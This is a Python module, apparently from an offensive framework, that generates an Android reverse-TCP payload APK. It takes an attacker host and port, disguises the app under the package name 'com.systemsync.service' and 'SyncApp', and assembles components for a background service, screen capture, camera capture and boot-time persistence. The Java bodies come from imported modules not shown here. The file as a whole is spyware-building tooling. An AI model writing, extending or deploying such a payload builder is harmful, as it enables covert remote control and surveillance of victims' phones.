import platform
from collections.abc import Sequence
from pathlib import Path

from libs.apk.inmemory import build_gradle_project
from libs.apk.models import (
    GradleWrapperFiles,
    JavaFile,
)
from libs.quasarix.android import (
    boot,
    camera,
    config,
    main,
    manifest,
    service,
)
from libs.quasarix.android.screen import (
    capture,
    consent,
)
from terasploit.module.payload import Payload


class AndroidReverseTCP(Payload):
    """Generating android reverse tcp payload."""

    OPTIONS: Sequence = ["LHOST", "LPORT"]

    def __init__(self) -> None:
        self.android_boot = boot.BootJava()
        self.android_manifest_xml = manifest.AndroidManifestXML()
        self.config = config.ConfigJava()
        self.main_activity = main.MainActivity()
        self.service = service.ServiceJava()
        self.screen_consent_activity = consent.ScreenConsentActivity()
        self.screen_capture = capture.ScreenCapture()
        self.camera = camera.CameraJava()

        # This is the path we are expecting for android-sdk
        self.android_sdk = Path.home() / "Android" / "Sdk"

        self.register_advanced_options(
            [
                self.opt("PACKAGE", "com.systemsync.service", False, "The package name to use in android payload", self.otype.STRING),
                self.opt("SDK_PATH", self.android_sdk, False, "The path for android sdk", self.otype.STRING),
                self.opt("JDK_PATH", self.get_linux_jdk21_path(), False, "The JDK version 21 path for apk building", self.otype.STRING),
            ]
        )

    def get_linux_jdk21_path(self) -> Path | None:
        """Get the linux path for jdk21, we need JDK 21 for this payload."""
        arch_map = {
            "x86_64": "amd64",
            "amd64": "amd64",
            "aarch64": "arm64",
            "arm64": "arm64",
            "armv7l": "armhf",
            "ppc64le": "ppc64el",
            "s390x": "s390x",
            "riscv64": "riscv64",
        }

        machine = platform.machine().lower()
        arch = arch_map.get(machine, machine)

        jvm_dir = Path("/usr/lib/jvm")

        # Candidate paths in order of likelihood
        candidates = [
            jvm_dir / f"java-21-openjdk-{arch}",  # Debian / Ubuntu / Kali / Mint
            jvm_dir / "java-21-openjdk",  # Arch / RHEL / Fedora / CentOS
        ]

        for path in candidates:
            if path.exists():
                return path

        # Fallback for RHEL/Fedora versioned directories (e.g., java-21-openjdk-21.0.4.0.7-1.el9.x86_64)
        if jvm_dir.exists():
            for entry in jvm_dir.iterdir():
                if entry.is_dir() and entry.name.startswith("java-21-openjdk"):
                    return entry

        return None

    def generate(self, ctx) -> bytes | str:
        """Generate the android apk."""
        host = ctx.get_option("LHOST")
        port = int(ctx.get_option("LPORT"))

        # Package name of the android apk
        package = ctx.get_option("PACKAGE")
        sdk = ctx.get_option("SDK_PATH")
        jdk = ctx.get_option("JDK_PATH")

        apk_bytes = build_gradle_project(
            manifest_xml=self.android_manifest_xml.generate(package),
            java_files=[
                JavaFile(
                    package_path=package,
                    filename="MainActivity.java",
                    content=self.main_activity.generate(package),
                ),
                JavaFile(
                    package_path=package,
                    filename="SyncService.java",
                    content=self.service.generate(package),
                ),
                JavaFile(
                    package_path=package,
                    filename="ScreenConsentActivity.java",
                    content=self.screen_consent_activity.generate(package),
                ),
                JavaFile(
                    package_path=package,
                    filename="ScreenCapture.java",
                    content=self.screen_capture.generate(package),
                ),
                JavaFile(
                    package_path=package,
                    filename="Config.java",
                    content=self.config.generate(host, port, package),
                ),
                JavaFile(
                    package_path=package,
                    filename="Capture.java",
                    content=self.camera.generate(package),
                ),
                JavaFile(
                    package_path=package,
                    filename="BootReceiver.java",
                    content=self.android_boot.generate(package),
                ),
            ],
            gradle_version="8.9",
            gradle_files=self.generate_gradle_files(sdk, package),
            package_name=package,
            out_dir=".",
            release=False,
            jdk_version=21,
            jdk_path=jdk,
            as_bytes=True,
        )
        return bytes(apk_bytes)

    def generate_gradle_files(self, android_sdk_path, package_name="com.systemsync.service"):
        """Generate gradle files."""
        settings_gradle = "\n".join(
            [
                "pluginManagement {",
                "    repositories {",
                "        google()",
                "        mavenCentral()",
                "        gradlePluginPortal()",
                "    }",
                "}",
                "dependencyResolutionManagement {",
                "    repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)",
                "    repositories {",
                "        google()",
                "        mavenCentral()",
                "    }",
                "}",
                "rootProject.name = 'SyncApp'",
                "include ':app'",
            ]
        )
        build_gradle = "\n".join(
            [
                "plugins {",
                "    id 'com.android.application' version '8.7.3' apply false",
                "}",
            ]
        )
        app_build_gradle = "\n".join(
            [
                "plugins {",
                "    id 'com.android.application'",
                "}",
                "android {",
                f"    namespace '{package_name}'",
                "    compileSdk 35",
                "    defaultConfig {",
                f"        applicationId '{package_name}'",
                "        minSdk 24",
                "        targetSdk 35",
                "        versionCode 1",
                "        versionName '1.0.0'",
                "    }",
                "}",
            ]
        )
        return GradleWrapperFiles(
            build_gradle=build_gradle,
            settings_gradle=settings_gradle,
            app_build_gradle=app_build_gradle,
            local_properties=f"sdk.dir={android_sdk_path}",
        )
